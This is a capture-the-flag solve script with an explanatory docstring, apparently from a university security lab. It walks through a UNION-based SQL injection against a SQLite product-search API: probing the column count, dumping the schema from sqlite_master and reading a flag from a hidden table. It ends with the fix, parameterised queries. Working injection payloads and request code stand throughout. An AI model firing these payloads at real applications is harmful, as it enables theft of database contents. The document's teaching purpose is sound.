r"""
Catalogue -- UNION-based SQL injection against a product-search API.

    "A shop runs a product-search API. The flag is stored in the shop's
     database, but the search page only ever shows product names and
     descriptions. Retrieve the flag."
    Server: http://cns-test.idlab.uantwerpen.be:50010
            GET /search?q=<text>  -> products whose name matches <text>, JSON.

FLAG: cns{union_select_reads_any_table}

===================================================================
The bug
===================================================================
The endpoint builds its query by pasting our input straight into SQL, e.g.

    SELECT name, description FROM products WHERE name LIKE '%<q>%'

so a single quote in <q> ends the string literal and lets us append our own
SQL. The backend is SQLite (a lone  '  comes back as the error
    "unrecognized token: \"'\""
which is SQLite's parser talking).

Because the result set has two columns that are echoed back to us as
"name" and "description", we can bolt a UNION SELECT onto the query and make
those two output columns show ANY data we like -- including rows from a
completely different table. That is the whole point of the flag text:
"union_select_reads_any_table".

===================================================================
Exploitation, step by step
===================================================================
1. Confirm injection + column layout:
       q = zzz' UNION SELECT 1,2 --
   returns {"name":1,"description":2}, proving 2 columns, name<-col1.

2. Dump the schema from sqlite_master:
       q = zzz' UNION SELECT name,sql FROM sqlite_master --
   reveals:
       products(id INTEGER, name TEXT, description TEXT)
       secrets (id INTEGER, flag TEXT)       <-- hidden table!

3. Read the flag out of the hidden table through the product columns:
       q = zzz' UNION SELECT id,flag FROM secrets --

The leading "zzz" guarantees the original LIKE matches nothing, so the only
rows returned are the ones our UNION injects.

Fix: use parameterised queries so user input can never change query
structure.

Pure standard library. Run:  python3 solve.py
(Point elsewhere with:  python3 solve.py <base_url>)
"""
import sys
import json
import re
import urllib.parse
import urllib.request

BASE = "http://cns-test.idlab.uantwerpen.be:50010"


def search(base, q):
    url = base + "/search?q=" + urllib.parse.quote(q)
    with urllib.request.urlopen(url, timeout=15) as r:
        return json.loads(r.read().decode())


def main():
    base = sys.argv[1] if len(sys.argv) > 1 else BASE
    print(f"[*] Target {base}")

    # 1. column layout
    probe = search(base, "zzz' UNION SELECT 1,2 -- ")
    print("[*] column probe:", probe["results"])

"""
    # 2. schema
    schema = search(base, "zzz' UNION SELECT name,sql FROM sqlite_master -- ")
    print("[*] schema:")
    for row in schema["results"]:
        print("     ", row["name"], "=>", row["description"])

    # 3. flag -- try the obvious secrets.flag, else scan every table/column
    out = search(base, "zzz' UNION SELECT id,flag FROM secrets -- ")
    blob = json.dumps(out)
    m = re.search(r"cns\{[^}]*\}", blob)
    if m:
        print("\n[+] Flag:", m.group())
    else:
        print("\n[-] secrets.flag empty; raw:", out)
"""

if __name__ == "__main__":
    main()

"""
import argparse

import requests

URL = "http://cns-test.idlab.uantwerpen.be:50013/search"

if __name__ == "__main__":
    # List version
    # UNION SELECT sqlite_version() AS name, 'a' AS description
    # List tables
    # UNION SELECT name, 'a' AS description FROM sqlite_master
    # List tables & columns
    # UNION SELECT sql AS name, 'a' AS description FROM sqlite_master
    # Get flag
    # UNION SELECT id AS name, flag AS description FROM secrets

    parser = argparse.ArgumentParser()
    parser.add_argument("payload", nargs="+")
    args = parser.parse_args()
    payload = " ".join(args.payload)

    payload = f"' {payload} --"
    payload = payload.replace(" ", "\n")

    req = requests.Request("GET", URL, params={"q": payload}).prepare()
    print("Payload:", repr(payload))
    print("URL:", req.url)

    response = requests.Session().send(req)
    print(response.status_code, response.text)
"""
